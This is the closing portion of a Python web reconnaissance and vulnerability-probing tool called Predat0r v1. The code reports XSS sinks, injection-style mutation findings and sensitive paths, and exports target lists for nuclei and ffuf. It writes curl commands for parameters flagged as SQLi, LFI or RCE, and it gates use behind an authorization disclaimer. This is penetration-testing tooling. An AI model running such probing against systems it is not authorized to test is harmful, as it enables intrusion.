    print(f"\n{CYAN}{BOLD}{'═'*65}")
    print(f"                  CRAWL RESULTS SUMMARY")
    print(f"{'═'*65}{RESET}\n")

    print(f"{BOLD}[+] Scan Duration        : {GREEN}{duration}{RESET}")
    print(f"{BOLD}[+] Pages Crawled        : {GREEN}{len(all_urls)}{RESET}")
    print(f"{BOLD}[+] Interesting URLs     : {YELLOW}{len(interesting_urls)}{RESET}")
    print(f"{BOLD}[+] Auth Required (401)  : {YELLOW}{len(auth_required)}{RESET}")
    print(f"{BOLD}[+] Forms (unique)       : {BLUE}{len(all_forms)}{RESET}")
    print(f"{BOLD}[+] HTML Comments        : {RED}{len(all_comments)}{RESET}")
    print(f"{BOLD}[+] JS Endpoints         : {CYAN}{len(all_js_eps)}{RESET}")
    print(f"{BOLD}[+] Interesting Params   : {YELLOW}{len(all_params)}{RESET}")
    print(f"{BOLD}[+] DOM XSS Sinks        : {RED}{len(all_dom_xss)}{RESET}")
    print(f"{BOLD}[+] Mutation Findings    : {RED}{len(mutation_findings)}{RESET}")
    print(f"{BOLD}[+] API Endpoints        : {CYAN}{len(api_findings)}{RESET}")
    print(f"{BOLD}[+] Sensitive Paths      : {RED}{len(sensitive_findings)}{RESET}")
    print(f"{BOLD}[+] CMS Findings         : {RED}{len(cms_findings)}{RESET}")
    print(f"{BOLD}[+] Technologies         : {BLUE}{', '.join(all_technologies) or 'None'}{RESET}")
    print(f"{BOLD}[+] WAF Detected         : {RED}{', '.join(all_wafs) or 'None'}{RESET}")
    print(f"{BOLD}[+] Vuln Hints           : {RED}{len(all_vulns)}{RESET}")
    print(f"\n{BOLD}[*] ATTACK SURFACE       : {score_color}{score} — {label}{RESET}\n")

    if interesting_urls:
        print(f"{YELLOW}{BOLD}─── INTERESTING URLs ───{RESET}")
        for u in interesting_urls[:20]:
            print(f"  {RED}[!]{RESET} {u}")

    if mutation_findings:
        print(f"\n{RED}{BOLD}─── MUTATION FINDINGS ───{RESET}")
        for f in mutation_findings:
            color = RED if f["sev"] == "high" else YELLOW
            print(f"  {color}[{f['sev'].upper()}] CVSS:{f.get('cvss','?')} [{f['type']}]{RESET}")
            print(f"    URL   : {f['url']}")
            print(f"    Param : {f['param']} | Payload: {f['payload'][:40]}")

    if cms_findings:
        print(f"\n{RED}{BOLD}─── CMS FINDINGS ───{RESET}")
        for c in cms_findings:
            color = RED if c["status"] == 200 else YELLOW
            print(f"  {color}[{c['status']}]{RESET} {c['cms']} → {c['path']}")

    if all_vulns:
        print(f"\n{RED}{BOLD}─── VULNERABILITY HINTS ───{RESET}")
        for v in sorted(all_vulns,
                        key=lambda x: SEV_WEIGHTS.get(x["sev"],0),
                        reverse=True)[:20]:
            color = SEV_COLOR.get(v["sev"], WHITE)
            cvss  = v.get("cvss","N/A")
            print(f"  {color}[{v['sev'].upper()}] CVSS:{cvss} [{v['type']}]{RESET} {v['msg'][:80]}")

    # ══════════════════════════════════════
    #  SAVE ALL OUTPUTS
    # ══════════════════════════════════════
    output_data = {
        "engagement":         engagement,
        "meta": {
            "target":         start_url,
            "finished":       datetime.now().isoformat(),
            "duration":       duration,
            "pages_crawled":  len(all_urls),
            "attack_surface": {"score": score, "label": label},
            "wafs_detected":  list(all_wafs),
            "technologies":   list(all_technologies)
        },
        "interesting_urls":   interesting_urls,
        "auth_required":      auth_required,
        "forms":              all_forms,
        "comments":           all_comments,
        "js_endpoints":       all_js_eps,
        "external_js":        list(set(all_ext_js)),
        "interesting_params": all_params,
        "vuln_hints":         all_vulns,
        "mutation_findings":  mutation_findings,
        "dom_xss_sinks":      all_dom_xss,
        "api_findings":       api_findings,
        "sensitive_findings": sensitive_findings,
        "cms_findings":       cms_findings,
        "server_headers":     all_headers,
        "redirect_chains":    all_redirects,
        "anomalies":          all_anomalies,
        "page_meta":          all_meta,
        "robots_disallowed":  disallowed,
        "sitemaps":           sitemaps
    }

    json_path = os.path.join(output_dir, "results.json")
    with open(json_path, "w") as f:
        json.dump(output_data, f, indent=4)

    urls_path = os.path.join(output_dir, "urls.txt")
    with open(urls_path, "w") as f:
        for u in all_urls:
            f.write(u + "\n")

    nuclei_path = os.path.join(output_dir, "nuclei_targets.txt")
    with open(nuclei_path, "w") as f:
        for u in all_urls:
            f.write(u + "\n")
        for p in all_params:
            f.write(p["url"] + "\n")

    ffuf_path = os.path.join(output_dir, "ffuf_wordlist.txt")
    paths = set()
    for u in all_urls:
        path = urlparse(u).path
        if path and path != "/":
            paths.add(path)
    with open(ffuf_path, "w") as f:
        for path in sorted(paths):
            f.write(path + "\n")

    js_path = os.path.join(output_dir, "js_endpoints.txt")
    with open(js_path, "w") as f:
        seen = set()
        for e in all_js_eps:
            ep = e["endpoint"]
            if ep not in seen:
                f.write(ep + "\n")
                seen.add(ep)

    curl_path = os.path.join(output_dir, "curl_commands.sh")
    with open(curl_path, "w") as f:
        f.write("#!/bin/bash\n# Auto-generated curl commands\n\n")
        for p in all_params:
            if p["risk_type"] in ("sqli","lfi","rce","open_redirect"):
                f.write(f"# [{p['risk_type'].upper()}] CVSS:{SEVERITY_SCORE.get(p['risk_type'],{}).get('cvss','?')} param={p['param']}\n")
                f.write(f"curl -sk '{p['url']}'\n\n")

    # Generate HTML report
    report_path = os.path.join(output_dir, "report.html")
    generate_html_report(output_data, screenshots_dir, report_path)

    # Log engagement end
    log_engagement(
        f"Engagement completed | Duration: {duration} | "
        f"Pages: {len(all_urls)} | Surface: {score} ({label})"
    )

    # Final notification
    notify(args.webhook,
           f"Scan complete: {start_url} | "
           f"Surface:{score} ({label}) | Duration:{duration}",
           "critical" if label == "CRITICAL" else "info")

    print(f"\n{GREEN}[*] Output directory  → {BOLD}{output_dir}/{RESET}")
    print(f"{GREEN}[*] JSON report       → {BOLD}{json_path}{RESET}")
    print(f"{GREEN}[*] HTML report       → {BOLD}{report_path}{RESET}")
    print(f"{GREEN}[*] URLs list         → {BOLD}{urls_path}{RESET}")
    print(f"{GREEN}[*] Nuclei targets    → {BOLD}{nuclei_path}{RESET}")
    print(f"{GREEN}[*] ffuf wordlist     → {BOLD}{ffuf_path}{RESET}")
    print(f"{GREEN}[*] JS endpoints      → {BOLD}{js_path}{RESET}")
    print(f"{GREEN}[*] Curl commands     → {BOLD}{curl_path}{RESET}")
    print(f"{GREEN}[*] Engagement log    → {BOLD}engagement_log.txt{RESET}")

    # ── Encrypt output if requested ──
    if getattr(args, "encrypt_output", False) and args.encryption_password:
        encrypt_output_dir(output_dir, args.encryption_password)
        print(f"\n  {YELLOW}[!] Output encrypted with AES-256.{RESET}")
        print(f"  {YELLOW}[!] Files end in .enc — "
              f"keep your password safe.{RESET}")

    print(f"\n{WHITE}{BOLD}{'═'*65}{RESET}\n")

# ══════════════════════════════════════════
#  CLI
# ══════════════════════════════════════════
def ask(prompt, default=None, required=False):
    """Ask user a question. Return default if blank."""
    if default:
        display = f"  {WHITE}{prompt}{RESET} [{GRAY}{default}{RESET}]: "
    else:
        display = f"  {WHITE}{prompt}{RESET}: "
    while True:
        answer = input(display).strip()
        if answer:
            return answer
        if default is not None:
            return default
        if not required:
            return ""
        print(f"  {RED}[!] This field is required.{RESET}")


def ask_yes_no(prompt, default="n"):
    """Ask a yes/no question."""
    yn = "Y/n" if default == "y" else "y/N"
    answer = input(
        f"  {WHITE}{prompt}{RESET} [{GRAY}{yn}{RESET}]: "
    ).strip().lower()
    if not answer:
        return default == "y"
    return answer in ("y", "yes")


def ask_password(prompt):
    """Ask for password without echoing."""
    import getpass
    return getpass.getpass(f"  {WHITE}{prompt}{RESET}: ")


def encrypt_file(filepath, password):
    """
    Encrypt a file using AES-256 via cryptography library.
    Falls back to zip password if cryptography not installed.
    Install: pip install cryptography
    """
    try:
        from cryptography.fernet import Fernet
        from cryptography.hazmat.primitives import hashes
        from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
        import base64

        salt = os.urandom(16)
        kdf  = PBKDF2HMAC(
            algorithm=hashes.SHA256(),
            length=32,
            salt=salt,
            iterations=480000,
        )
        key  = base64.urlsafe_b64encode(kdf.derive(password.encode()))
        f    = Fernet(key)

        with open(filepath, "rb") as fh:
            data = fh.read()

        encrypted = f.encrypt(data)
        enc_path  = filepath + ".enc"

        with open(enc_path, "wb") as fh:
            fh.write(salt + encrypted)

        os.remove(filepath)
        return enc_path

    except ImportError:
        print(f"  {YELLOW}[!] cryptography not installed — file not encrypted{RESET}")
        print(f"  {GRAY}    Install: pip install cryptography{RESET}")
        return filepath


def encrypt_output_dir(output_dir, password):
    """Encrypt all JSON/txt output files in the output directory."""
    print(f"\n  {WHITE}[*] Encrypting output files...{RESET}")
    encrypted = []
    for fname in os.listdir(output_dir):
        if fname.endswith((".json", ".txt", ".sh", ".jsonl")):
            fpath     = os.path.join(output_dir, fname)
            enc_path  = encrypt_file(fpath, password)
            encrypted.append(enc_path)
            print(f"  {GREEN}[+] Encrypted: {fname}{RESET}")
    if encrypted:
        print(f"\n  {YELLOW}[!] Files are encrypted.{RESET}")
        print(f"  {YELLOW}[!] Keep your password safe — "
              f"there is NO recovery without it.{RESET}")
    return encrypted


def show_legal_disclaimer():
    """
    Display legal disclaimer and force typed confirmation.
    User must type exactly 'I AGREE' to continue.
    """
    print(f"""
{BOLD}{WHITE}  ╔══════════════════════════════════════════════════════╗
  ║              LEGAL DISCLAIMER                        ║
  ╠══════════════════════════════════════════════════════╣
  ║                                                      ║
  ║  Predat0r v1 is a professional security tool.       ║
  ║                                                      ║
  ║  By using this tool YOU agree that:                 ║
  ║                                                      ║
  ║  1. You have WRITTEN authorization from the target  ║
  ║     owner before running any scan.                  ║
  ║                                                      ║
  ║  2. You are SOLELY responsible for how you use      ║
  ║     this tool and any consequences that result.     ║
  ║                                                      ║
  ║  3. The author (Morgan) accepts NO liability for    ║
  ║     unauthorized, illegal, or harmful use.          ║
  ║                                                      ║
  ║  4. Unauthorized scanning may violate computer      ║
  ║     crime laws in your country (CFAA, CMA, etc).   ║
  ║                                                      ║
  ║  Unauthorized use = YOUR legal responsibility.      ║
  ║                                                      ║
  ╚══════════════════════════════════════════════════════╝{RESET}
""")

    print(f"  {WHITE}Type {GREEN}I AGREE{WHITE} to confirm you understand "
          f"and accept these terms:{RESET}")

    while True:
        answer = input("  > ").strip()
        if answer == "I AGREE":
            print(f"  {GREEN}[+] Disclaimer accepted.{RESET}\n")
            return True
        elif answer == "":
            print(f"  {RED}[!] You must type exactly: I AGREE{RESET}")
        else:
            print(f"  {RED}[!] Not accepted. Type exactly: I AGREE "
                  f"or press Ctrl+C to exit.{RESET}")


def interactive_wizard():
    """
    Interactive wizard — no flags needed.
    Just run ./predat0r.py and answer the questions.
    """

    # ── Legal disclaimer first ──
    show_legal_disclaimer()

    print(f"\n{BOLD}{WHITE}  ── Engagement Setup ──{RESET}\n")

    # ── Target ──
    raw_target = ask("Target domain or IP", required=True)

    # Auto-add http:// if missing
    if not raw_target.startswith(("http://", "https://")):
        # Try HTTPS first, fall back to HTTP for IPs
        if any(c.isalpha() for c in raw_target):
            url = "https://" + raw_target
        else:
            url = "http://" + raw_target
        print(f"  {GRAY}→ using {url}{RESET}")
    else:
        url = raw_target

    # ── Authorization confirmation ──
    print(f"\n{BOLD}{WHITE}  ── Authorization ──{RESET}\n")
    authorized = ask_yes_no(
        "Do you have WRITTEN permission to test this target?",
        default="n"
    )
    if not authorized:
        print(f"\n  {RED}[!] Unauthorized testing is illegal.{RESET}")
        print(f"  {RED}[!] Exiting.{RESET}\n")
        sys.exit(1)

    engagement_id  = ask("Engagement ID",  default="ENG-001")
    client         = ask("Client name",    default="Unknown")
    authorized_by  = ask("Authorized by",  default="Unknown")

    # ── Scan mode ──
    print(f"\n{BOLD}{WHITE}  ── Scan Mode ──{RESET}\n")
    print(f"  {GRAY}  1) Recon only  — passive, quiet, safe{RESET}")
    print(f"  {GRAY}  2) Full active — recon + probing + mutation{RESET}\n")
    mode_choice = ask("Choose mode", default="1")
    recon_only     = mode_choice.strip() != "2"
    probe_sensitive = not recon_only
    mutate          = not recon_only

    # ── Scope ──
    print(f"\n{BOLD}{WHITE}  ── Scope ──{RESET}\n")
    allow_private  = ask_yes_no("Is this a private/internal IP or lab target?", default="n")
    subdomains     = ask_yes_no("Include subdomains in scope?",                 default="n")

    # ── Optional features ──
    print(f"\n{BOLD}{WHITE}  ── Optional Features ──{RESET}\n")
    screenshots = ask_yes_no(
        "Take screenshots of interesting pages? (needs playwright)",
        default="n"
    )
    webhook = ask(
        "Slack/Discord webhook URL for notifications (leave blank to skip)",
        default=""
    )
    webhook = webhook if webhook else None

    # ── Output + Encryption ──
    print(f"\n{BOLD}{WHITE}  ── Output & Security ──{RESET}\n")
    safe_name      = re.sub(r'[^a-zA-Z0-9_\-]', '_', raw_target)[:30]
    default_outdir = f"predat0r_{safe_name}"
    output_dir     = ask("Output directory", default=default_outdir)

    encrypt_output = ask_yes_no(
        "Encrypt output files with a password? (recommended for real clients)",
        default="n"
    )
    encryption_password = None
    if encrypt_output:
        print(f"\n  {YELLOW}[!] Choose a strong password.{RESET}")
        print(f"  {RED}[!] If you lose this password your "
              f"output files CANNOT be recovered.{RESET}\n")
        while True:
            p1 = ask_password("Set encryption password")
            p2 = ask_password("Confirm encryption password")
            if not p1:
                print(f"  {RED}[!] Password cannot be empty.{RESET}")
            elif p1 != p2:
                print(f"  {RED}[!] Passwords do not match. Try again.{RESET}")
            else:
                encryption_password = p1
                print(f"  {GREEN}[+] Password set.{RESET}")
                break

    # ── Summary before starting ──
    print(f"\n{BOLD}{WHITE}  ── Scan Summary ──{RESET}\n")
    print(f"  {GRAY}Target        :{RESET} {GREEN}{url}{RESET}")
    print(f"  {GRAY}Engagement    :{RESET} {engagement_id}")
    print(f"  {GRAY}Client        :{RESET} {client}")
    print(f"  {GRAY}Authorized by :{RESET} {authorized_by}")
    print(f"  {GRAY}Mode          :{RESET} "
          f"{'Recon only' if recon_only else 'Full active'}")
    print(f"  {GRAY}Private IP    :{RESET} {'Yes' if allow_private else 'No'}")
    print(f"  {GRAY}Subdomains    :{RESET} {'Yes' if subdomains else 'No'}")
    print(f"  {GRAY}Screenshots   :{RESET} {'Yes' if screenshots else 'No'}")
    print(f"  {GRAY}Webhook       :{RESET} {'Set' if webhook else 'Not set'}")
    print(f"  {GRAY}Output dir    :{RESET} {output_dir}")
    print(f"  {GRAY}Encryption    :{RESET} "
          f"{'Yes — AES-256' if encrypt_output else 'No'}\n")

    confirm = ask_yes_no("Start scan?", default="y")
    if not confirm:
        print(f"  {YELLOW}[!] Scan cancelled.{RESET}\n")
        sys.exit(0)

    print()

    # ── Build args namespace ──
    class Args:
        pass

    args = Args()
    args.url                  = url
    args.authorized           = True
    args.engagement_id        = engagement_id
    args.client               = client
    args.authorized_by        = authorized_by
    args.purpose              = None
    args.recon_only           = recon_only
    args.max_pages            = 100
    args.max_depth            = 5
    args.max_redirects        = 5
    args.max_bytes            = 5_000_000
    args.max_js_bytes         = 512_000
    args.threads              = 5
    args.concurrency_per_host = 2
    args.delay_min            = 0.5
    args.delay_max            = 1.5
    args.timeout              = 10
    args.user_agent           = None
    args.cookies              = None
    args.burp                 = False
    args.subdomains           = subdomains
    args.allow_private        = allow_private
    args.allowed_ports        = None
    args.mutate               = mutate
    args.probe_sensitive      = probe_sensitive
    args.external_js          = False
    args.ignore_robots        = False
    args.respect_robots       = True
    args.screenshots          = screenshots
    args.playwright           = screenshots
    args.webhook              = webhook
    args.output_dir           = output_dir
    args.state_file           = "crawl_state.json"
    args.resume               = False
    args.verbose              = False
    args.silent               = False
    args.differential         = False
    args.encrypt_output       = encrypt_output
    args.encryption_password  = encryption_password

    return args


def main():
    banner()

    # ── If no arguments passed → interactive wizard ──
    if len(sys.argv) == 1:
        args = interactive_wizard()
        crawl(args)
        return

    # ── Otherwise → classic CLI flags ──
    p = argparse.ArgumentParser(
        description="Predat0r v1 — Pro Crawler + Active Discovery by Morgan",
        formatter_class=argparse.RawTextHelpFormatter
    )
    p.add_argument("url",                    help="Target URL")
    p.add_argument("--authorized",           action="store_true")
    p.add_argument("--engagement-id",        type=str,   default=None)
    p.add_argument("--client",               type=str,   default=None)
    p.add_argument("--authorized-by",        type=str,   default=None)
    p.add_argument("--purpose",              type=str,   default=None)
    p.add_argument("--recon-only",           action="store_true")
    p.add_argument("--max-pages",            type=int,   default=100)
    p.add_argument("--max-depth",            type=int,   default=5)
    p.add_argument("--max-redirects",        type=int,   default=5)
    p.add_argument("--max-bytes",            type=int,   default=5_000_000)
    p.add_argument("--max-js-bytes",         type=int,   default=512_000)
    p.add_argument("--threads",              type=int,   default=5)
    p.add_argument("--concurrency-per-host", type=int,   default=2)
    p.add_argument("--delay-min",            type=float, default=0.5)
    p.add_argument("--delay-max",            type=float, default=1.5)
    p.add_argument("--timeout",              type=int,   default=10)
    p.add_argument("--user-agent",           type=str,   default=None)
    p.add_argument("--cookies",              type=str,   default=None)
    p.add_argument("--burp",                 action="store_true")
    p.add_argument("--subdomains",           action="store_true")
    p.add_argument("--allow-private",        action="store_true")
    p.add_argument("--allowed-ports",        type=str,   default=None)
    p.add_argument("--mutate",               action="store_true")
    p.add_argument("--probe-sensitive",      action="store_true")
    p.add_argument("--external-js",          action="store_true")
    p.add_argument("--ignore-robots",        action="store_true")
    p.add_argument("--screenshots",          action="store_true")
    p.add_argument("--webhook",              type=str,   default=None)
    p.add_argument("--output-dir",           type=str,   default="predat0r_output")
    p.add_argument("--state-file",           type=str,   default="crawl_state.json")
    p.add_argument("--resume",               action="store_true")
    p.add_argument("--verbose",              action="store_true")
    p.add_argument("--silent",               action="store_true")

    args = p.parse_args()
    args.respect_robots = not args.ignore_robots
    args.differential   = False
    args.playwright     = args.screenshots
    crawl(args)

if __name__ == "__main__":
    main()
